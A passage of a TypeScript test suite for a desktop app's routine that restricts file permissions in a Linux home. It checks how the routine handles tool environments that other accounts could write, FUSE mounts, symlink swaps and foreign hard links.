    it('removes a uv that holds the top of a FUSE mount another account made below it after the verdict read the table', async () => {
      fs.chmodSync(site, 0o644);
      const mounted = folder(path.join(home, 'uv', 'tools', 'x'), 0o700);
      control.onAnotherDevice.add(mounted);
      control.mountInfo = () => (control.lstatCalls.includes(mounted) ? `36 25 0:50 / ${mounted} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n` : '');

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);
      expect(warnings('private_files_discarded_a_tool_environment_another_account_could_write')[0][4]).toEqual({ entry: path.join('uv', 'tools', 'x'), reason: 'another-owner' });
    });

    /* An administrator can already act as root. */
    it('keeps a uv that is the top of a FUSE mount an administrator made, as root’s, by the account directory getent lists', async () => {
      const tools = path.join(home, 'uv');
      const admin = process.getuid!() + 2;
      linuxAccounts({ admins: [{ name: 'ops', uid: admin }] });
      control.mountInfo = `36 25 0:50 / ${tools} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs ops@host:/ rw,user_id=${admin},group_id=27,allow_other\n`;
      control.renameFails = new Map([[tools, 'EBUSY']]);

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.existsSync(tools)).toBe(true);
      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toBeNull();
    });

    it('leaves every mode in an exposed uv it can’t move as it is, writes no marker, refuses the sidecar’s start for that launch only, and judges uv again at the next launch', async () => {
      const tools = path.join(home, 'uv');
      control.renameFails = new Map([[tools, 'EBUSY']]);

      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'incomplete', changed: 0, failures: 1, failure: { kind: 'entry', entry: tools, code: null } });

      expect(modeOf(site)).toBe(0o664);
      expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
      const refusal = await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 });
      expect(refusal).toEqual(new PrivateFolderError('cannot-remove-shared-folder', tools));
      // The home itself is not refused, so Cowork goes on.
      expect(refusalOfHome(home)).toBeNull();
      expect(() => pinPrivateDir(home, LINUX)).not.toThrow();

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete', failure: { entry: tools } });
      expect(modeOf(site)).toBe(0o664);

      control.renameFails = new Map();
      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
      expect(fs.existsSync(tools)).toBe(false);
      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toBeNull();
    });

    /* The start stops waiting for the pass after three minutes, and the pass
     * reaches uv only after the store roots. */
    it('makes the verdict itself for a start that comes before the pass reaches uv, and the pass then takes that same verdict', async () => {
      const files = folder(path.join(home, 'files'), 0o755);
      const readdir = fs.promises.readdir;
      let release!: () => void;
      const held = new Promise<void>((resolve) => {
        release = resolve;
      });
      let reached!: () => void;
      const atFiles = new Promise<void>((resolve) => {
        reached = resolve;
      });
      vi.spyOn(fs.promises, 'readdir').mockImplementation((async (...args: Parameters<typeof fs.promises.readdir>) => {
        if (fs.statSync(String(args[0])).ino === fs.statSync(files).ino) {
          reached();
          await held;
        }
        return readdir(...args);
      }) as typeof fs.promises.readdir);

      const pass = tightenHomeOnce(home, LINUX);
      await atFiles;
      expect(fs.existsSync(path.join(home, 'uv'))).toBe(true);

      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toBeNull();
      expect(fs.existsSync(path.join(home, 'uv'))).toBe(false);

      release();
      expect(await pass).toMatchObject({ kind: 'tightened' });
      expect(warnings('private_files_discarded_a_tool_environment_another_account_could_write')).toHaveLength(1);
    });

    it('refuses the start as not yet checked once its limit passes while the verdict is still being made', async () => {
      const readdir = fs.promises.readdir;
      let release!: () => void;
      const held = new Promise<void>((resolve) => {
        release = resolve;
      });
      vi.spyOn(fs.promises, 'readdir').mockImplementation((async (...args: Parameters<typeof fs.promises.readdir>) => {
        if (fs.statSync(String(args[0])).ino === fs.statSync(path.join(home, 'uv')).ino) await held;
        return readdir(...args);
      }) as typeof fs.promises.readdir);

      const refusal = await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 50 });

      expect(refusal).toEqual(new PrivateFolderError('tool-environment-unchecked', path.join(home, 'uv')));
      expect(refusal?.message).toBe(`Cowork has not finished checking whether another account could change ${path.join(home, 'uv')}, which holds code that runs as you, so it won't start from it yet. Start Cowork again in a few minutes. If this keeps happening, remove that folder, and Cowork installs it again`);
      release();
      // The verdict it waited for goes on, and the next ask takes it.
      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toBeNull();
    });

    /* The sidecar must never start from a uv no one has judged, and a
     * judgment that could not finish judged nothing. */
    it('refuses the start, and leaves uv and its modes as they are, when the judgment itself fails', async () => {
      control.lstatFails = new Map([[site, 'EIO']]);

      const refusal = await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 });

      expect(refusal).toEqual(new PrivateFolderError('tool-environment-unchecked', path.join(home, 'uv')));
      expect(warnings('private_files_could_not_check_a_tool_environment')).toHaveLength(1);
      control.lstatFails = new Map();
      expect([fs.existsSync(path.join(home, 'uv')), modeOf(site)]).toEqual([true, 0o664]);
      expect(refusalOfHome(home)).toBeNull();
    });

    /* A pass that can't read the mount table can't finish, so it writes no
     * marker, and the start's verdict on `uv` refuses for the table itself
     * before any lookup in the home, as for the marker: where the table
     * can't say, another account's FUSE mount may sit at the home, and its
     * daemon would answer that lookup, and may never answer. */
    it.each(['EACCES', 'EMFILE'])('refuses the start from a uv in a home with no marker when the mount table read fails with %s, before the pass and after it, with no lookup in the home', async (code) => {
      control.ownedByAnotherAccount = new Set([site]);
      control.mountInfoFails = code;
      const unread = { refusal: 'mount-table-unread', entry: home };
      const realpaths = vi.spyOn(fs.promises, 'realpath');
      const opens = vi.spyOn(fs.promises, 'open');

      expect(await homePassIsDone(home, LINUX)).toBe(false);
      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toMatchObject(unread);
      expect([...realpaths.mock.calls, ...opens.mock.calls]).toEqual([]);
      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete' });
      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toMatchObject(unread);

      expect([fs.existsSync(site), fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))]).toEqual([true, false]);
    });

    it('takes no home as done where the mount table read fails, one that holds the marker included, and looks nothing up there', async () => {
      fs.writeFileSync(path.join(home, PRIVATE_MODES_MARKER), MARKER_BODY, { mode: 0o600 });
      control.mountInfoFails = 'EACCES';
      const realpaths = vi.spyOn(fs.promises, 'realpath');
      const opens = vi.spyOn(fs.promises, 'open');

      expect(await homePassIsDone(home, LINUX)).toBe(false);
      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toMatchObject({ refusal: 'mount-table-unread', entry: home });
      expect([...realpaths.mock.calls, ...opens.mock.calls]).toEqual([]);
    });

    it('judges nothing for the start once the home pass has written its marker, or on Windows', async () => {
      chmodTree(path.join(home, 'uv'));
      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
      fs.chmodSync(site, 0o666);
      const lstats = control.lstatCalls.length;

      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toBeNull();
      expect(await toolEnvironmentRefusal(home, { ...WINDOWS, limitMs: 5_000 })).toBeNull();

      expect(control.lstatCalls.slice(lstats).filter((entry) => entry.startsWith(path.join(home, 'uv')))).toEqual([]);
      expect(fs.existsSync(path.join(home, 'uv'))).toBe(true);
    });

    /* 0755 folders and 0644 files: nothing another account could write. */
    function chmodTree(dir: string): void {
      fs.chmodSync(dir, 0o755);
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        const full = path.join(dir, entry.name);
        if (entry.isDirectory()) chmodTree(full);
        else fs.chmodSync(full, 0o644);
      }
    }
  });

  /* Kernels before 3.15 and older gVisor sandboxes write fdinfo with no
   * `mnt_id` line, and a missing fdinfo reads as no mount ID too, so the
   * device number alone keeps the removal on the home's filesystem. fdinfo is
   * read only on Linux. */
  it.runIf(process.platform === 'linux').each([
    ['fdinfo has no mnt_id line', 'pos:\t0\nflags:\t02100000\n'],
    ['fdinfo is missing', { code: 'ENOENT' }],
  ])('removes the OTA UI cache, and records the marker, where %s', async (_case, fdInfo) => {
    write(path.join(home, 'ui-cache', 'current', 'index.html'), 0o664, '<html>old</html>');
    control.fdInfo = fdInfo;

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

    expect(fs.existsSync(path.join(home, 'ui-cache'))).toBe(false);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
  });

  /* Read as no mount ID, a failed read would let the removal cross a mount
   * the kernel could have named. */
  it.runIf(process.platform === 'linux')('keeps the OTA UI cache, and records no marker, when fdinfo can’t be read for another reason', async () => {
    const bundle = write(path.join(home, 'ui-cache', 'current', 'index.html'), 0o664, '<html>old</html>');
    control.fdInfo = { code: 'EMFILE' };

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete' });

    expect(fs.readFileSync(bundle, 'utf8')).toBe('<html>old</html>');
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
  });

  it.runIf(process.platform === 'linux').each([
    ['fdinfo has no mnt_id line', true, 'pos:\t0\nflags:\t02100000\n'],
    ['fdinfo is missing', true, { code: 'ENOENT' }],
    ['fdinfo can’t be read for another reason', false, { code: 'EMFILE' }],
  ])('removes a tree on its parent’s mount where %s: %s', async (_case, removed, fdInfo) => {
    const tree = folder(path.join(root, 'tree'), 0o755);
    write(path.join(tree, 'below', 'notes.md'), 0o644);
    control.fdInfo = fdInfo;

    const removal = removeTreeOnParentMount(tree);

    if (removed) await expect(removal).resolves.toBeUndefined();
    else await expect(removal).rejects.toMatchObject({ code: 'EMFILE' });
    expect(fs.existsSync(tree)).toBe(!removed);
  });

  /* Where there is no /proc, no mount is listed, and the device number alone
   * keeps the pass on the home's filesystem. Any other failure to read the
   * table leaves the pass incomplete, so it never enters a mount it could
   * have listed. */
  it.each([
    ['is missing', 'ENOENT', 'tightened'],
    ['can’t be read for another reason', 'EACCES', 'incomplete'],
  ])('passes a home on Linux whose mount table %s: %s', async (_case, code, kind) => {
    const notes = write(path.join(home, 'notes.md'), 0o644);
    control.mountInfoFails = code;

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind });

    expect(modeOf(notes)).toBe(kind === 'tightened' ? 0o600 : 0o644);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(kind === 'tightened');
  });

  /* The pass reads the table again before it walks (`runOncePass`), and a
   * walk with no mount listed could enter one the table would have named,
   * change modes there and write the marker, so the next launch never
   * checks that folder again. */
  it('ends the pass incomplete, changing no mode and writing no marker, where its first read of the table works and its own next read fails', async () => {
    const notes = write(path.join(home, 'notes.md'), 0o644);
    control.mountInfoFailures = [null, 'EACCES'];

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete' });
    expect(modeOf(notes)).toBe(0o644);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
  });

  it('keeps a mounted folder and its contents during ui-cache cleanup', async () => {
    const cache = folder(path.join(home, 'ui-cache'), 0o775);
    const mount = folder(path.join(cache, 'volume'), 0o755);
    const note = write(path.join(mount, 'notes.md'), 0o644, 'user data');
    control.onAnotherDevice.add(mount);

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete' });
    expect(fs.readFileSync(note, 'utf8')).toBe('user data');
    expect(control.lstatCalls).not.toContain(note);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
  });

  /* The rename takes the mount with its folder, and the removal after it
   * stops at the mount. */
  it('keeps a mounted folder and its contents when it moves an exposed uv out of the way', async () => {
    vi.useFakeTimers({ toFake: ['Date'], now: new Date('2026-11-28T12:00:00.000Z') });
    try {
      const tools = folder(path.join(home, 'uv'), 0o775);
      const mount = folder(path.join(tools, 'volume'), 0o755);
      write(path.join(mount, 'notes.md'), 0o644, 'user data');
      const { dev, ino } = fs.lstatSync(tools, { bigint: true });
      const discarded = path.join(home, `.cowork-discarded-uv-20261128T120000.000Z-id-${dev}-${ino}`);
      control.onAnotherDevice = new Set([mount, path.join(discarded, 'volume')]);

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect(fs.readFileSync(path.join(discarded, 'volume', 'notes.md'), 'utf8')).toBe('user data');
      expect(control.lstatCalls).not.toContain(path.join(mount, 'notes.md'));
      expect(fs.existsSync(tools)).toBe(false);
      expect(warnings('private_files_could_not_remove_a_discarded_tool_environment')).toHaveLength(1);
    } finally {
      vi.useRealTimers();
    }
  });

  it('preserves modes in same-device Linux mounts of a file and a directory during the initial check', async () => {
    const mount = folder(path.join(home, 'mounted data'), 0o755);
    const below = write(path.join(mount, 'notes.md'), 0o644);
    const file = write(path.join(home, 'mounted-file'), 0o644);
    control.mountInfo = [mount, file].map((entry, index) =>
      `${index + 2} 1 8:1 / ${entry.replace(/ /g, '\\040')} rw - ext4 /dev/test rw`,
    ).join('\n');

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

    expect([modeOf(mount), modeOf(below), modeOf(file)]).toEqual([0o755, 0o644, 0o644]);
    expect(control.lstatCalls).not.toContain(below);
  });

  it('stays on the home device: entries on another device keep their modes and are not entered', async () => {
    const mount = folder(path.join(home, 'mounted'), 0o755);
    const below = write(path.join(mount, 'notes.md'), 0o644);
    const db = write(path.join(home, 'cowork.db'), 0o644);
    control.onAnotherDevice = new Set([mount]);

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 0 });

    expect(modeOf(mount)).toBe(0o755);
    expect(modeOf(db)).toBe(0o600);
    expect(control.lstatCalls).not.toContain(below);
  });

  it('leaves an entry replaced between its lstat and its open, and still completes the pass', async () => {
    const replaced = write(path.join(home, 'state.json'), 0o644);
    const db = write(path.join(home, 'cowork.db'), 0o644);
    control.replaceBeforeOpen = { entry: replaced, by: 'file' };

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 0 });

    // The replacement is a new file inside a private folder; the pass never saw it.
    expect(fs.readFileSync(replaced, 'utf8')).toBe('replaced');
    expect(modeOf(replaced)).toBe(0o644);
    expect(modeOf(db)).toBe(0o600);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
    expect(warnings('private_files_could_not_tighten_every_entry_in_a_home')).toHaveLength(0);
  });

  it('never follows an entry replaced by a link between its lstat and its open', async () => {
    const outside = write(path.join(root, 'outside.txt'), 0o644);
    const replaced = write(path.join(home, 'notes.md'), 0o644);
    control.replaceBeforeOpen = { entry: replaced, by: { linkTo: outside } };

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

    expect(fs.lstatSync(replaced).isSymbolicLink()).toBe(true);
    expect(modeOf(outside)).toBe(0o644);
  });

  it('makes no change on win32', async () => {
    const db = write(path.join(home, 'cowork.db'), 0o644);
    const dir = folder(path.join(home, 'projects'), 0o755);

    expect(await tightenHomeOnce(home, WINDOWS)).toEqual({ kind: 'skipped', reason: 'windows' });
    expect(modeOf(db)).toBe(0o644);
    expect(modeOf(dir)).toBe(0o755);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
  });
});

/* The exported judgment the home pass makes of its `uv`, on its own: what it
 * returns for each kind of entry, and that it changes no mode. */
describe('provenExposure', () => {
  let dir: string;
  beforeEach(() => {
    dir = folder(path.join(root, 'env'), 0o755);
  });

  it('finds nothing at a name that holds nothing', async () => {
    expect(await provenExposure(path.join(dir, 'missing'), LINUX)).toEqual({ kind: 'absent' });
  });

  it.each(['EACCES', 'EPERM'])('finds an entry whose own lstat fails with %s not proven', async (code) => {
    control.lstatFails = new Map([[dir, code]]);

    expect(await provenExposure(dir, LINUX)).toEqual({ kind: 'not-proven', entry: dir });
  });

  it('judges a file by itself, and a folder by everything below it, changing no mode', async () => {
    const kept = write(path.join(dir, 'kept.py'), 0o644);
    const open = write(path.join(dir, 'lib', 'open.py'), 0o646);

    expect(await provenExposure(kept, LINUX)).toEqual({ kind: 'not-exposed' });
    expect(await provenExposure(open, LINUX)).toEqual({ kind: 'exposed', entry: open, reason: 'other-write' });
    expect(await provenExposure(dir, { ...LINUX, named: '/named/env' })).toEqual({ kind: 'exposed', entry: path.join('/named/env', 'lib', 'open.py'), reason: 'other-write' });
    expect([modeOf(kept), modeOf(open), modeOf(dir)]).toEqual([0o644, 0o646, 0o755]);
  });

  /* Root's system files often have many names, as macOS's /usr/bin shims
   * do, so by default each of root's entries is root's. In a folder of the
   * user's, such as the home's `uv`, `root-made` takes only what root made
   * there. */
  it('counts another account’s entry as exposed, and root’s file with a second name as root’s, or as another account’s under root-made', async () => {
    const theirs = write(path.join(dir, 'theirs.py'), 0o600);
    control.ownedByAnotherAccount = new Set([theirs]);
    expect(await provenExposure(dir, LINUX)).toEqual({ kind: 'exposed', entry: theirs, reason: 'another-owner' });

    control.ownedByAnotherAccount = new Set();
    const second = path.join(dir, 'shim');
    fs.linkSync(theirs, second);
    control.ownedByRoot = new Set([theirs, second]);
    expect(await provenExposure(second, LINUX)).toEqual({ kind: 'not-exposed' });
    expect(await provenExposure(second, { ...LINUX, rootsEntries: 'root-made' })).toEqual({ kind: 'exposed', entry: second, reason: 'another-owner' });
  });

  it('judges root’s one-name link under root-made by what it leads to, as exposed when another account owns that', async () => {
    const theirs = write(path.join(root, 'theirs.py'), 0o644);
    const rootsFile = write(path.join(root, 'roots.py'), 0o644);
    const toTheirs = path.join(dir, 'to-theirs');
    const toRoots = path.join(dir, 'to-roots');
    fs.symlinkSync(theirs, toTheirs);
    fs.symlinkSync(rootsFile, toRoots);
    control.ownedByAnotherAccount = new Set([theirs]);
    control.ownedByRoot = new Set([toTheirs, toRoots, rootsFile]);
    const rootMade = { ...LINUX, rootsEntries: 'root-made' } as const;

    expect(await provenExposure(toRoots, rootMade)).toEqual({ kind: 'not-exposed' });
    expect(await provenExposure(toTheirs, rootMade)).toEqual({ kind: 'exposed', entry: toTheirs, reason: 'another-owner' });
    // By default root's link is root's, and its own mode means nothing.
    expect(await provenExposure(toTheirs, LINUX)).toEqual({ kind: 'not-exposed' });
  });

  /* Nothing shows whether another account can write what such a link leads
   * to, so the caller warns and keeps the folder; a target root's or an
   * administrator's that others can write is exposure. */
  it('finds root’s one-name link under root-made not proven when its target can’t be reached, and exposed when others can write root’s target', async () => {
    const locked = folder(path.join(root, 'locked'), 0o755);
    const behind = write(path.join(locked, 'site.py'), 0o644);
    const open = write(path.join(root, 'open.py'), 0o666);
    control.ownedByRoot = new Set([behind, open]);
    fs.chmodSync(locked, 0o000);
    const toBehind = path.join(dir, 'to-behind');
    const toOpen = path.join(dir, 'to-open');
    fs.symlinkSync(behind, toBehind);
    fs.symlinkSync(open, toOpen);
    control.ownedByRoot.add(toBehind).add(toOpen);
    const rootMade = { ...LINUX, rootsEntries: 'root-made' } as const;
    try {
      expect(await provenExposure(toBehind, rootMade)).toEqual({ kind: 'not-proven', entry: toBehind });
      expect(await provenExposure(toOpen, rootMade)).toEqual({ kind: 'exposed', entry: toOpen, reason: 'other-write' });
    } finally {
      fs.chmodSync(locked, 0o755);
    }
  });

  /* The sidecar runs what a folder outside uv holds through root's link to
   * it, and the walk of uv never follows the link. */
  it('checks the directly linked tool folder but refuses a second tree without inspecting or removing it', async () => {
    const outside = folder(path.join(root, 'opt', 'site'), 0o755);
    const locked = folder(path.join(outside, 'locked'), 0o755);
    const theirs = write(path.join(root, 'opt', 'other', 'theirs.py'), 0o644);
    control.ownedByRoot = new Set([outside, locked, path.dirname(theirs)]);
    const toOutside = path.join(dir, 'site-packages');
    fs.symlinkSync(outside, toOutside);
    control.ownedByRoot.add(toOutside);
    const rootMade = { ...LINUX, rootsEntries: 'root-made' } as const;

    expect(await provenExposure(dir, rootMade)).toEqual({ kind: 'not-exposed' });

    fs.chmodSync(locked, 0o000);
    try {
      expect(await provenExposure(dir, rootMade)).toEqual({ kind: 'not-proven', entry: toOutside });
    } finally {
      fs.chmodSync(locked, 0o755);
    }

    control.ownedByAnotherAccount.add(theirs);
    fs.symlinkSync(path.dirname(theirs), path.join(locked, 'other'));
    control.ownedByRoot.add(path.join(locked, 'other'));
    await expect(provenExposure(dir, rootMade)).rejects.toMatchObject({ refusal: 'external-link-unchecked', entry: toOutside });
    expect(control.lstatCalls).not.toContain(theirs);
    fs.unlinkSync(path.join(locked, 'other'));
    const inside = write(path.join(locked, 'theirs.py'), 0o644);
    control.ownedByAnotherAccount.add(inside);
    expect(await provenExposure(dir, rootMade)).toEqual({ kind: 'exposed', entry: toOutside, reason: 'another-owner' });
  });

  /* As python.org's root:admin 0775 framework folders: the folder's own
   * write bits let no other account write it, but the sidecar runs what it
   * holds through the link. */
  it('judges root’s one-name link under root-made to root’s folder outside, which its group can write and whose group holds only an administrator, by everything below that folder', async () => {
    const outside = folder(path.join(root, 'opt', 'lib'), 0o775);
    const locked = folder(path.join(outside, 'locked'), 0o755);
    control.ownedByRoot = new Set([outside, locked]);
    // Another account is the user's uid plus 1 here (`foreign`), and the administrator plus 2.
    linuxAccounts({ team: ['ops'], teamGid: fs.statSync(outside).gid, admins: [{ name: 'ops', uid: process.getuid!() + 2 }] });
    const toOutside = path.join(dir, 'site-packages');
    fs.symlinkSync(outside, toOutside);
    control.ownedByRoot.add(toOutside);
    const rootMade = { ...LINUX, rootsEntries: 'root-made' } as const;

    expect(await provenExposure(dir, rootMade)).toEqual({ kind: 'not-exposed' });

    fs.chmodSync(locked, 0o000);
    try {
      expect(await provenExposure(dir, rootMade)).toEqual({ kind: 'not-proven', entry: toOutside });
    } finally {
      fs.chmodSync(locked, 0o755);
    }

    control.ownedByAnotherAccount.add(write(path.join(outside, 'theirs.py'), 0o644));
    expect(await provenExposure(dir, rootMade)).toEqual({ kind: 'exposed', entry: toOutside, reason: 'another-owner' });
  });

  /* A pipe is no file the walk can judge by its bytes, but the
   * proven-exposure test (`exposureWith`) still reads who can write it. */
  it.each([
    ['exposed when others can write it', 0o666, (toPipe: string) => ({ kind: 'exposed', entry: toPipe, reason: 'other-write' })],
    ['not exposed when no other account can write it', 0o644, () => ({ kind: 'not-exposed' })],
  ])('judges root’s one-name link under root-made to root’s pipe by who can write the pipe: %s', async (_case, mode, expected) => {
    const pipe = rootsPipe(path.join(root, 'pipe'));
    fs.chmodSync(pipe, mode);
    const toPipe = path.join(dir, 'to-pipe');
    fs.symlinkSync(pipe, toPipe);
    control.ownedByRoot.add(toPipe);

    expect(await provenExposure(toPipe, { ...LINUX, rootsEntries: 'root-made' })).toEqual(expected(toPipe));
  });

  /* An administrator can already act as root. */
  it('counts an administrator’s entry like root’s, by default, and another account’s under root-made unless it is a link with one name', async () => {
    const user = os.userInfo().username;
    execFile.mockImplementation((cmd: string, args: string[], _opts: unknown, cb: (err: Error | null, stdout?: string) => void) => {
      if (!cmd.endsWith('/getent')) return cb(new Error(`not found: ${cmd}`));
      const answer = args[0] === 'group' ? `sudo:x:27:ops\nown:x:${process.getgid!()}:\n` : `root:x:0:0::/root:/bin/sh\n${user}:x:${process.getuid!()}:${process.getgid!()}::/home/${user}:/bin/sh\nops:x:${process.getuid!() + 1}:27::/home/ops:/bin/sh\n`;
      return cb(null, answer);
    });
    const admins = write(path.join(dir, 'admins.py'), 0o644);
    control.ownedByAnotherAccount = new Set([admins]);

    expect(await provenExposure(dir, LINUX)).toEqual({ kind: 'not-exposed' });
    expect(await provenExposure(dir, { ...LINUX, rootsEntries: 'root-made' })).toEqual({ kind: 'exposed', entry: admins, reason: 'another-owner' });
  });

  /* Whoever can write `dir` can swap a folder in it for a link, or remove
   * it, between the walk's lstat and its open: the walk neither follows the
   * link nor fails, and judges the rest. */
  it.each([
    ['swapped for a link to a folder another account could write', (entry: string) => ({ entry, by: { linkTo: folder(path.join(root, 'open'), 0o777) } })],
    ['swapped for a file', (entry: string) => ({ entry, by: 'file' as const })],
    ['removed', (entry: string) => ({ entry, by: 'nothing' as const })],
  ])('judges the rest of a folder whose child folder is %s between its lstat and its open', async (_case, replace) => {
    const child = folder(path.join(dir, 'a-child'), 0o755);
    write(path.join(child, 'site.py'), 0o644);
    write(path.join(dir, 'z-kept.py'), 0o644);
    control.replaceBeforeOpen = replace(child);

    expect(await provenExposure(dir, LINUX)).toEqual({ kind: 'not-exposed' });

    expect(control.replaceBeforeOpen).toBeNull();
    expect(control.lstatCalls).toContain(path.join(dir, 'z-kept.py'));
  });

  it('never enters a mount point it is told of', async () => {
    const mounted = folder(path.join(dir, 'mounted'), 0o755);
    write(path.join(mounted, 'open.py'), 0o666);

    expect(await provenExposure(dir, { ...LINUX, mountPoints: new Set([mounted]) })).toEqual({ kind: 'not-exposed' });
  });

  it('finds an entry it can’t read not proven, at the top or below, and reads on past one below', async () => {
    const unread = folder(path.join(dir, 'a-unread'), 0o755);
    const open = write(path.join(dir, 'z-open.py'), 0o666);
    control.openDenied = new Set([unread]);
    expect(await provenExposure(dir, LINUX)).toEqual({ kind: 'exposed', entry: open, reason: 'other-write' });

    fs.chmodSync(open, 0o644);
    expect(await provenExposure(dir, LINUX)).toEqual({ kind: 'not-proven', entry: unread });

    control.lstatFails = new Map([[dir, 'EACCES']]);
    expect(await provenExposure(dir, LINUX)).toEqual({ kind: 'not-proven', entry: dir });
  });

  it('rejects on an error that says nothing about access, and on a folder swapped while it reads it', async () => {
    const lib = folder(path.join(dir, 'lib'), 0o755);
    control.lstatFails = new Map([[path.join(lib, 'site.py'), 'EIO']]);
    write(path.join(lib, 'site.py'), 0o644);
    await expect(provenExposure(dir, LINUX)).rejects.toMatchObject({ code: 'EIO' });

    control.lstatFails = new Map();
    control.changedDirectoryIdentity = lib;
    await expect(provenExposure(dir, LINUX)).rejects.toBeInstanceOf(ChangedWhileChecked);
  });
});

/* The legacy `~/.anton`, whose marker anton's own walk of that folder shares. */
describe('cutForeignHardLinksOnce', () => {
  let legacy: string;
  const marker = () => path.join(legacy, HARD_LINKS_CUT_MARKER);
  beforeEach(() => {
    legacy = folder(path.join(root, '.anton'), 0o755);
  });

  it('takes a folder whose marker shows as done when the mount table read fails', async () => {
    write(path.join(legacy, 'notes.md'), 0o644);
    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toMatchObject({ kind: 'tightened' });
    control.mountInfoFails = 'EMFILE';

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'already-tightened' });
  });

  /* anton's walk of `~/.anton` takes root's entries by its own rule: it
   * follows root's link to see whose entry it leads to, gives the user a copy
   * of root's readable file, and writes no marker while it passes over one
   * the user can't read. The cut writes the marker anton trusts, so it leaves
   * every entry root owns to that walk, as an older build left a `~/.anton`
   * at 0775 in a shared group, where a sudo run or another account can leave
   * root's link that leads to another account's folder. */
  it.each([
    ['one-name readable file', () => write(path.join(legacy, '.env'), 0o644, 'ANTON_MINDS_URL=prod')],
    ['folder the user can list and search', () => folder(path.join(legacy, 'memory'), 0o755)],
    ['file the user can’t read', () => write(path.join(legacy, 'data_vault', 'key'), 0o600)],
    // The same bits for its group and others, whichever the user is in.
    ['folder the user can search but not list', () => folder(path.join(legacy, 'artifacts'), 0o711)],
    ['one-name link to a folder another account owns and can write', () => {
      const theirs = folder(path.join(root, 'theirs'), 0o777);
      control.ownedByAnotherAccount.add(theirs);
      const link = path.join(folder(path.join(legacy, 'sessions'), 0o755), 's1');
      fs.symlinkSync(theirs, link);
      return link;
    }],
    ['one-name link to the user’s own folder', () => {
      const link = path.join(folder(path.join(legacy, 'sessions'), 0o755), 's1');
      fs.symlinkSync(folder(path.join(root, 'mine'), 0o700), link);
      return link;
    }],
  ])('records no marker over root’s %s, and leaves it as it is to anton’s walk', async (_case, make) => {
    const rootsEntry = make();
    const mode = modeOf(rootsEntry);
    control.ownedByRoot = new Set([rootsEntry]);

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'left-unchecked', changed: 0, skipped: 0, unchecked: 1 });

    expect(fs.existsSync(marker())).toBe(false);
    expect(modeOf(rootsEntry)).toBe(mode);
    expect(warnings('private_files_left_entries_it_could_not_check_in_the_legacy_home')).toHaveLength(1);
  });

  it('records no marker while root’s file with a second name is there, as anton refuses it', async () => {
    const second = path.join(legacy, 'memory', 'lessons.md');
    fs.mkdirSync(path.dirname(second), { recursive: true });
    fs.linkSync(write(path.join(root, 'elsewhere.md'), 0o644), second);
    control.ownedByRoot = new Set([second]);

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'left-unchecked', changed: 0, skipped: 0, unchecked: 1 });
    expect(fs.existsSync(marker())).toBe(false);
  });

  it('gives each file with a second name its own 0600 inode, once, behind its marker, so the other name sees nothing the user writes', async () => {
    const lessons = write(path.join(legacy, 'memory', 'topics', 'lessons.md'), 0o644, 'kept');
    const planted = path.join(root, 'planted.md');
    fs.linkSync(lessons, planted);
    const env = write(path.join(legacy, '.env'), 0o644);
    const memory = path.join(legacy, 'memory');
    fs.chmodSync(memory, 0o755);

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 0 });

    expect(fs.readFileSync(lessons, 'utf8')).toBe('kept');
